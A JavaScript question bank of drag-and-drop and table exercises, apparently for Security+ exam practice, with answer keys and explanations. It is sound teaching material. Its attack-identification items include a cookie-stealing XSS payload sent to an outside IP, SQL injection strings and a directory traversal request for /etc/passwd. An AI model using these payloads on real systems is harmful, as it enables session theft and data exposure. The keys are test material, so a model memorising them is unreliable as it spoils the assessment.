/* Original performance-based questions (PBQs), 4 per exam set.
 * Each exam draws 2–6 of the 7 PBQs in its pool (see pbqs2.js for the rest).
 * Types:
 *  match – drag tiles onto targets (reuse: tiles may be used more than once)
 *  order – drag items into the correct sequence
 *  table – choose a value from a drop-down in every editable cell
 */
window.PBQS = (() => {
  const S = (opts, ans) => ({ opts, ans });

  const set1 = [
    {
      type: "match", d: 2, obj: "2.4", title: "Attack identification",
      prompt: "A SOC analyst collected the following indicators. Drag the attack type that BEST matches each indicator. Not all attack types will be used.",
      reuse: false,
      targets: [
        { text: "Authentication logs show one login attempt with the password \"Spring2024!\" against 400 different accounts, repeated every 30 minutes.", answer: "Password spraying" },
        { text: "Authentication logs show 12,000 failed attempts against the single account \"jsmith\" within five minutes.", answer: "Brute force" },
        { text: "Web log: GET /products.php?id=7' OR '1'='1' -- HTTP/1.1", answer: "SQL injection" },
        { text: "A blog comment contains: <script>new Image().src='http://203.0.113.9/c?='+document.cookie</script>", answer: "Cross-site scripting" },
        { text: "Web log: GET /download?file=../../../../etc/passwd HTTP/1.1", answer: "Directory traversal" },
        { text: "A captured Kerberos ticket is retransmitted an hour later to access a file server.", answer: "Replay attack" },
      ],
      tiles: ["Password spraying", "Brute force", "SQL injection", "Cross-site scripting", "Directory traversal", "Replay attack", "Rainbow table", "Buffer overflow", "CSRF"],
      x: "Spraying = one password, many accounts (avoids lockout). Brute force = many passwords, one account. ' OR '1'='1 is classic SQLi, <script> injected into stored content is XSS, ../ sequences are directory traversal, and re-sending captured credentials/tickets is a replay attack.",
    },
    {
      type: "order", d: 4, obj: "4.8", title: "Incident response process",
      prompt: "A company is formalizing its incident response plan. Drag the phases into the correct order, from FIRST to LAST.",
      items: ["Preparation", "Detection", "Analysis", "Containment", "Eradication", "Recovery", "Lessons learned"],
      x: "SY0-701 incident response process: Preparation → Detection → Analysis → Containment → Eradication → Recovery → Lessons learned.",
    },
    {
      type: "table", d: 4, obj: "4.5", title: "Firewall rule configuration",
      prompt: "A web server (10.10.1.10) sits in the DMZ. It must be reachable by the public ONLY over encrypted web traffic. The web server must query the internal Microsoft SQL Server database (10.20.1.20). Administrators in 10.30.1.0/24 manage the web server over an encrypted command-line session. Internet hosts must never reach the database. All other traffic must be blocked. Configure the port and action for each rule.",
      columns: ["#", "Source", "Destination", "Port", "Action"],
      rows: [
        ["1", "Any", "10.10.1.10", S(["21", "22", "23", "80", "443", "1433", "3389"], "443"), S(["Allow", "Deny"], "Allow")],
        ["2", "10.10.1.10", "10.20.1.20", S(["21", "22", "23", "80", "443", "1433", "3306"], "1433"), S(["Allow", "Deny"], "Allow")],
        ["3", "10.30.1.0/24", "10.10.1.10", S(["21", "22", "23", "80", "443", "1433", "3389"], "22"), S(["Allow", "Deny"], "Allow")],
        ["4", "Any", "10.20.1.20", "1433", S(["Allow", "Deny"], "Deny")],
        ["5", "Any", "Any", "Any", S(["Allow", "Deny"], "Deny")],
      ],
      x: "HTTPS uses TCP 443, Microsoft SQL Server uses TCP 1433, and SSH (encrypted remote shell) uses TCP 22. Direct internet access to the database is denied and the rule base ends with an implicit/explicit deny-all.",
    },
    {
      type: "match", d: 1, obj: "1.1", title: "Security control types",
      prompt: "Drag the control type that BEST describes each control. Each control type is used once.",
      reuse: false,
      targets: [
        { text: "A sign on the perimeter fence reads \"Premises under 24/7 video surveillance\".", answer: "Deterrent" },
        { text: "An IDS raises an alert when it sees traffic that matches a known exploit signature.", answer: "Detective" },
        { text: "Systems infected with ransomware are reimaged and restored from backups.", answer: "Corrective" },
        { text: "A firewall rule blocks all inbound Telnet traffic.", answer: "Preventive" },
        { text: "The acceptable use policy states that employees must lock their workstation when they leave their desk.", answer: "Directive" },
        { text: "A legacy system cannot be patched, so it is placed on an isolated VLAN with strict ACLs.", answer: "Compensating" },
      ],
      tiles: ["Preventive", "Detective", "Corrective", "Deterrent", "Directive", "Compensating"],
      x: "Deterrent controls discourage, detective controls identify, corrective controls restore, preventive controls block, directive controls instruct behaviour, and compensating controls substitute for a control that cannot be implemented.",
    },
  ];

  const set2 = [
    {
      type: "match", d: 4, obj: "4.5", title: "Ports and protocols",
      prompt: "Drag the default port onto each secure or management service. Not all ports will be used.",
      reuse: false,
      targets: [
        { text: "SSH / SFTP", answer: "22" },
        { text: "HTTPS", answer: "443" },
        { text: "LDAPS", answer: "636" },
        { text: "IMAPS", answer: "993" },
        { text: "RDP", answer: "3389" },
        { text: "DNS", answer: "53" },
        { text: "SNMP (agent queries)", answer: "161" },
      ],
      tiles: ["22", "23", "53", "110", "143", "161", "389", "443", "636", "993", "3389"],
      x: "SSH/SFTP 22, HTTPS 443, LDAPS 636 (LDAP is 389), IMAPS 993 (IMAP is 143), RDP 3389, DNS 53, SNMP 161. Telnet 23 and POP3 110 are insecure distractors.",
    },
    {
      type: "order", d: 4, obj: "4.8", title: "Order of volatility",
      prompt: "A forensic investigator arrives at a running, compromised server. Drag the evidence sources into the order they should be collected, from MOST volatile to LEAST volatile.",
      items: ["CPU registers and cache", "Random access memory (RAM)", "Swap / page file and temporary files", "Local hard disk", "Remote logging and monitoring data", "Archived backup media"],
      x: "Collect the most volatile data first: CPU registers/cache → RAM → swap/temp files → disk → remote logs → archival media (RFC 3227).",
    },
    {
      type: "table", d: 4, obj: "4.1", title: "Wireless network configuration",
      prompt: "Configure three new SSIDs. Corporate laptops have machine certificates and must use the strongest authentication. Visitors receive a daily passphrase and must reach only the internet. Building sensors support only passphrase-based authentication and must be isolated from all other systems.",
      columns: ["SSID", "Security mode", "Authentication", "Network placement"],
      rows: [
        ["CORP", S(["WEP", "WPA2-TKIP", "WPA3-Personal", "WPA3-Enterprise"], "WPA3-Enterprise"), S(["Open", "Pre-shared key (SAE)", "802.1X with EAP-TLS", "MAC filtering only"], "802.1X with EAP-TLS"), S(["Corporate VLAN", "Guest VLAN (internet only)", "Isolated IoT VLAN"], "Corporate VLAN")],
        ["GUEST", S(["WEP", "WPA2-TKIP", "WPA3-Personal", "WPA3-Enterprise"], "WPA3-Personal"), S(["Open", "Pre-shared key (SAE)", "802.1X with EAP-TLS", "MAC filtering only"], "Pre-shared key (SAE)"), S(["Corporate VLAN", "Guest VLAN (internet only)", "Isolated IoT VLAN"], "Guest VLAN (internet only)")],
        ["SENSORS", S(["WEP", "WPA2-TKIP", "WPA3-Personal", "WPA3-Enterprise"], "WPA3-Personal"), S(["Open", "Pre-shared key (SAE)", "802.1X with EAP-TLS", "MAC filtering only"], "Pre-shared key (SAE)"), S(["Corporate VLAN", "Guest VLAN (internet only)", "Isolated IoT VLAN"], "Isolated IoT VLAN")],
      ],
      x: "Certificate-based EAP-TLS requires WPA3-Enterprise (802.1X/RADIUS). Passphrase-based networks use WPA3-Personal with SAE. Segment guests to an internet-only VLAN and IoT devices to an isolated VLAN. WEP, TKIP and MAC filtering alone are insecure.",
    },
    {
      type: "match", d: 2, obj: "2.2", title: "Social engineering",
      prompt: "Drag the social engineering technique onto each scenario. Not all techniques will be used.",
      reuse: false,
      targets: [
        { text: "All employees receive an email that appears to come from IT asking them to reset their password through a link.", answer: "Phishing" },
        { text: "A caller claiming to be from the bank's fraud department asks a clerk to read back a one-time code.", answer: "Vishing" },
        { text: "Employees receive a text message about a failed package delivery with a link to reschedule.", answer: "Smishing" },
        { text: "A carefully crafted email that references a pending acquisition is sent only to the CEO.", answer: "Whaling" },
        { text: "Attackers compromise an industry association website that the target's engineers visit daily.", answer: "Watering hole" },
        { text: "An attacker registers examp1e.com to capture users who mistype the company's domain.", answer: "Typosquatting" },
        { text: "A vendor's real mailbox is compromised and used to send an invoice with new bank account details.", answer: "Business email compromise" },
      ],
      tiles: ["Phishing", "Vishing", "Smishing", "Whaling", "Watering hole", "Typosquatting", "Business email compromise", "Tailgating", "Shoulder surfing"],
      x: "Phishing = mass email, vishing = voice, smishing = SMS, whaling = targets executives, watering hole = compromise a site the victims visit, typosquatting = look-alike domains, BEC = abuse of a legitimate business mailbox for fraud.",
    },
  ];

  const set3 = [
    {
      type: "match", d: 1, obj: "1.4", title: "Cryptographic solutions",
      prompt: "Drag the cryptographic solution that BEST meets each requirement. Not all solutions will be used.",
      reuse: false,
      targets: [
        { text: "Encrypt several terabytes of data at rest quickly.", answer: "AES-256" },
        { text: "Two hosts must derive a shared session key over an untrusted network with forward secrecy.", answer: "ECDHE key exchange" },
        { text: "Verify that a downloaded ISO image has not been altered.", answer: "SHA-256 hash" },
        { text: "Prove to a third party that a specific manager approved a purchase order (non-repudiation).", answer: "Digital signature" },
        { text: "Store user passwords in an application database.", answer: "Salted bcrypt / PBKDF2" },
        { text: "Protect a CA's private keys in a tamper-resistant appliance in the data center.", answer: "HSM" },
        { text: "Store the full-disk encryption key on a chip on a laptop's motherboard.", answer: "TPM" },
      ],
      tiles: ["AES-256", "ECDHE key exchange", "SHA-256 hash", "Digital signature", "Salted bcrypt / PBKDF2", "HSM", "TPM", "MD5", "DES", "Steganography"],
      x: "Symmetric AES for bulk data, (EC)DHE for key agreement with perfect forward secrecy, hashes for integrity, signatures for non-repudiation, salted key-stretching for passwords, HSMs for enterprise key protection, and TPMs for device-bound keys. MD5 and DES are deprecated.",
    },
    {
      type: "order", d: 1, obj: "1.4", title: "Obtaining a server certificate",
      prompt: "An administrator needs a publicly trusted TLS certificate for a new web server. Drag the steps into the correct order.",
      items: ["Generate a public/private key pair on the server", "Create a certificate signing request (CSR)", "Submit the CSR to the certificate authority", "CA validates the requester's control of the domain", "CA signs and issues the certificate", "Install the certificate and intermediate chain on the server"],
      x: "The key pair is generated first; the CSR carries the public key; the CA validates and signs; finally the certificate and its chain are installed. The private key never leaves the server.",
    },
    {
      type: "table", d: 4, obj: "4.9", title: "Log analysis",
      prompt: "Review each log excerpt. Select the attack that is occurring and the BEST immediate response.",
      columns: ["Log excerpt", "Attack", "Best response"],
      rows: [
        [{ code: "10:02:11 GET /search?q=%27%20UNION%20SELECT%20username,password%20FROM%20users-- 200" }, S(["SQL injection", "Brute force", "DNS tunneling", "Port scan", "Cross-site scripting"], "SQL injection"), S(["Deploy WAF rule and use parameterized queries", "Enforce account lockout and block source IP", "Block the domain with DNS filtering and isolate the host", "Block the source at the perimeter and tune the IPS"], "Deploy WAF rule and use parameterized queries")],
        [{ code: "sshd: Failed password for root from 198.51.100.23 (x 2,431 in 03:00)" }, S(["SQL injection", "Brute force", "DNS tunneling", "Port scan", "Cross-site scripting"], "Brute force"), S(["Deploy WAF rule and use parameterized queries", "Enforce account lockout and block source IP", "Block the domain with DNS filtering and isolate the host", "Block the source at the perimeter and tune the IPS"], "Enforce account lockout and block source IP")],
        [{ code: "query: aGVsbG8gd29ybGQ.x7f3q9.ex-data.net TXT (x 18,000 from 10.1.4.77 in 1h)" }, S(["SQL injection", "Brute force", "DNS tunneling", "Port scan", "Cross-site scripting"], "DNS tunneling"), S(["Deploy WAF rule and use parameterized queries", "Enforce account lockout and block source IP", "Block the domain with DNS filtering and isolate the host", "Block the source at the perimeter and tune the IPS"], "Block the domain with DNS filtering and isolate the host")],
        [{ code: "DROP TCP 203.0.113.50:41022 -> 10.0.0.8:21,22,23,25,53,80,110,135,139,443 SYN" }, S(["SQL injection", "Brute force", "DNS tunneling", "Port scan", "Cross-site scripting"], "Port scan"), S(["Deploy WAF rule and use parameterized queries", "Enforce account lockout and block source IP", "Block the domain with DNS filtering and isolate the host", "Block the source at the perimeter and tune the IPS"], "Block the source at the perimeter and tune the IPS")],
      ],
      x: "UNION SELECT in a parameter = SQL injection. Thousands of failed SSH logins = brute force. Many long, encoded TXT lookups to one domain from an internal host = DNS tunneling/exfiltration (the internal host is likely compromised). Sequential SYNs to many ports = reconnaissance port scan.",
    },
    {
      type: "match", d: 5, obj: "5.1", title: "Data roles and responsibilities",
      prompt: "Drag the data role onto its description. Not all roles will be used.",
      reuse: false,
      targets: [
        { text: "Senior business leader accountable for a data set who decides its classification.", answer: "Data owner" },
        { text: "Organization that determines the purposes and means of processing personal data.", answer: "Data controller" },
        { text: "Third party that processes personal data on behalf of another organization.", answer: "Data processor" },
        { text: "IT staff who implement backups, access controls and encryption for the data day to day.", answer: "Data custodian" },
        { text: "The individual whom the personal data describes.", answer: "Data subject" },
      ],
      tiles: ["Data owner", "Data controller", "Data processor", "Data custodian", "Data subject", "Data broker", "Privacy auditor"],
      x: "Owner = accountable/classifies, controller = decides why and how personal data is processed, processor = acts on the controller's behalf, custodian/steward = operational protection, subject = the person the data is about.",
    },
  ];

  const set4 = [
    {
      type: "match", d: 3, obj: "3.2", title: "Security appliances",
      prompt: "Drag the network appliance or tool that BEST fits each description. Not all items will be used.",
      reuse: false,
      targets: [
        { text: "Inspects HTTP requests to a web application and blocks SQL injection and XSS payloads.", answer: "WAF" },
        { text: "Hardened host that administrators must connect to before reaching servers in a secure zone.", answer: "Jump server" },
        { text: "Sits inline and actively drops traffic that matches attack signatures.", answer: "IPS" },
        { text: "Receives a copy of traffic from a SPAN port and only generates alerts.", answer: "IDS" },
        { text: "Aggregates and correlates logs from many sources and raises alerts.", answer: "SIEM" },
        { text: "Distributes incoming client requests across a pool of web servers.", answer: "Load balancer" },
        { text: "Filters and caches outbound web requests made by internal users.", answer: "Forward proxy" },
      ],
      tiles: ["WAF", "Jump server", "IPS", "IDS", "SIEM", "Load balancer", "Forward proxy", "VPN concentrator", "Reverse proxy"],
      x: "A WAF protects web apps at layer 7, a jump server is a controlled admin entry point, an IPS is inline/active, an IDS is passive, a SIEM correlates logs, a load balancer spreads load, and a forward proxy mediates outbound user traffic.",
    },
    {
      type: "order", d: 4, obj: "4.3", title: "Vulnerability management lifecycle",
      prompt: "Drag the vulnerability management activities into the correct order.",
      items: ["Build an asset inventory and define the scan scope", "Run an authenticated vulnerability scan", "Analyze findings and prioritize using CVSS and exposure", "Apply the patch or a compensating control", "Rescan to validate the remediation", "Report results and document exceptions"],
      x: "Identify assets → scan → analyze/prioritize (CVSS, exposure, false positives) → remediate → validate with a rescan → report.",
    },
    {
      type: "table", d: 4, obj: "4.5", title: "Firewall ACL evaluation",
      prompt: "A firewall processes the following ACL top-down and stops at the FIRST match.\n\n1  PERMIT TCP  any            -> 10.0.0.5   eq 443\n2  DENY   TCP  203.0.113.0/24 -> any        any\n3  PERMIT TCP  any            -> 10.0.0.6   eq 25\n4  PERMIT UDP  10.0.0.0/24    -> any        eq 53\n5  DENY   IP   any            -> any\n\nFor each packet, select the action taken and the rule that matched.",
      columns: ["Packet", "Action", "Matching rule"],
      rows: [
        [{ code: "TCP 203.0.113.7 → 10.0.0.5:443" }, S(["Permit", "Deny"], "Permit"), S(["1", "2", "3", "4", "5"], "1")],
        [{ code: "TCP 203.0.113.7 → 10.0.0.6:25" }, S(["Permit", "Deny"], "Deny"), S(["1", "2", "3", "4", "5"], "2")],
        [{ code: "TCP 198.51.100.4 → 10.0.0.6:25" }, S(["Permit", "Deny"], "Permit"), S(["1", "2", "3", "4", "5"], "3")],
        [{ code: "UDP 10.0.0.20 → 192.0.2.53:53" }, S(["Permit", "Deny"], "Permit"), S(["1", "2", "3", "4", "5"], "4")],
        [{ code: "TCP 198.51.100.4 → 10.0.0.5:22" }, S(["Permit", "Deny"], "Deny"), S(["1", "2", "3", "4", "5"], "5")],
      ],
      x: "Rule order matters: the first packet matches rule 1 before reaching the deny for 203.0.113.0/24. The second packet does not match rule 1 (different host) and is denied by rule 2. Unmatched traffic falls through to the explicit deny in rule 5.",
    },
    {
      type: "match", d: 2, obj: "2.4", title: "Malware types",
      prompt: "Drag the malware type onto each description. Not all types will be used.",
      reuse: false,
      targets: [
        { text: "Encrypts user files and demands payment in cryptocurrency.", answer: "Ransomware" },
        { text: "Self-replicates across the network by exploiting an SMB vulnerability without user action.", answer: "Worm" },
        { text: "A free PDF converter that silently installs a remote access backdoor.", answer: "Trojan" },
        { text: "Modifies the kernel to hide its processes and files from the operating system.", answer: "Rootkit" },
        { text: "Captures everything typed to steal credentials.", answer: "Keylogger" },
        { text: "Deletes the payroll database if a specific developer's account is ever disabled.", answer: "Logic bomb" },
        { text: "Runs only in memory through PowerShell and leaves no executable on disk.", answer: "Fileless malware" },
      ],
      tiles: ["Ransomware", "Worm", "Trojan", "Rootkit", "Keylogger", "Logic bomb", "Fileless malware", "Adware", "Bloatware"],
      x: "Ransomware extorts, worms self-propagate, trojans masquerade as legitimate software, rootkits hide at a privileged level, keyloggers capture keystrokes, logic bombs trigger on a condition, and fileless malware lives in memory using built-in tools.",
    },
  ];

  const set5 = [
    {
      type: "match", d: 4, obj: "4.6", title: "Authentication factors",
      prompt: "Drag the authentication factor category onto each item. Categories may be used more than once.",
      reuse: true,
      targets: [
        { text: "Six-digit PIN", answer: "Something you know" },
        { text: "Smart card", answer: "Something you have" },
        { text: "Fingerprint scan", answer: "Something you are" },
        { text: "Login allowed only when GPS shows the device inside the office", answer: "Somewhere you are" },
        { text: "TOTP code from an authenticator app on a phone", answer: "Something you have" },
        { text: "Voice recognition", answer: "Something you are" },
        { text: "Answer to a security question", answer: "Something you know" },
        { text: "Hardware FIDO2 security key", answer: "Something you have" },
      ],
      tiles: ["Something you know", "Something you have", "Something you are", "Somewhere you are"],
      x: "Knowledge (PIN, security answers), possession (smart card, TOTP device, FIDO2 key), inherence (biometrics) and location factors. A TOTP code proves possession of the device that generates it.",
    },
    {
      type: "order", d: 1, obj: "1.3", title: "Change management",
      prompt: "A firewall firmware upgrade must go through the change management process. Drag the steps into the correct order.",
      items: ["Submit a change request with business justification", "Perform an impact analysis and define a backout plan", "Obtain approval from the change advisory board (CAB)", "Test the change in a staging environment", "Implement the change during the approved maintenance window", "Verify functionality and update documentation and diagrams"],
      x: "Request → impact analysis/backout plan → CAB approval → test → implement in the maintenance window → validate and update documentation.",
    },
    {
      type: "table", d: 5, obj: "5.2", title: "Quantitative risk analysis",
      prompt: "Calculate the single loss expectancy (SLE = AV × EF) and annualized loss expectancy (ALE = SLE × ARO) for each risk.",
      columns: ["Asset / threat", "Asset value", "Exposure factor", "ARO", "SLE", "ALE"],
      rows: [
        ["Database server / ransomware", "$200,000", "25%", "0.5", S(["$2,000", "$20,000", "$25,000", "$40,000", "$50,000", "$100,000", "$2,000,000"], "$50,000"), S(["$2,000", "$20,000", "$25,000", "$40,000", "$50,000", "$100,000", "$2,000,000"], "$25,000")],
        ["Laptop / theft", "$2,000", "100%", "10", S(["$2,000", "$20,000", "$25,000", "$40,000", "$50,000", "$100,000", "$2,000,000"], "$2,000"), S(["$2,000", "$20,000", "$25,000", "$40,000", "$50,000", "$100,000", "$2,000,000"], "$20,000")],
        ["Data center / flood", "$5,000,000", "40%", "0.02", S(["$2,000", "$20,000", "$25,000", "$40,000", "$50,000", "$100,000", "$2,000,000"], "$2,000,000"), S(["$2,000", "$20,000", "$25,000", "$40,000", "$50,000", "$100,000", "$2,000,000"], "$40,000")],
      ],
      x: "$200,000 × 25% = $50,000 SLE; × 0.5 = $25,000 ALE. $2,000 × 100% = $2,000; × 10 = $20,000. $5,000,000 × 40% = $2,000,000; × 0.02 = $40,000.",
    },
    {
      type: "match", d: 4, obj: "4.6", title: "Access control models",
      prompt: "Drag the access control model onto each description. Not all models will be used.",
      reuse: false,
      targets: [
        { text: "The operating system enforces access by comparing classification labels with user clearance; users cannot change it.", answer: "Mandatory (MAC)" },
        { text: "The creator of a file decides who else may read or modify it.", answer: "Discretionary (DAC)" },
        { text: "Permissions are assigned to job functions such as \"Accounts Payable Clerk\" and users inherit them.", answer: "Role-based (RBAC)" },
        { text: "Access is granted when department = Finance AND device is compliant AND the request is during business hours.", answer: "Attribute-based (ABAC)" },
        { text: "A global rule set applies to everyone, for example: no VPN logins from outside the country.", answer: "Rule-based" },
      ],
      tiles: ["Mandatory (MAC)", "Discretionary (DAC)", "Role-based (RBAC)", "Attribute-based (ABAC)", "Rule-based", "Federation", "Single sign-on"],
      x: "MAC uses labels/clearances, DAC lets owners decide, RBAC maps permissions to roles, ABAC evaluates multiple attributes, and rule-based access applies administrator-defined global rules. Federation and SSO are authentication concepts, not authorization models.",
    },
  ];

  return [set1, set2, set3, set4, set5];
})();
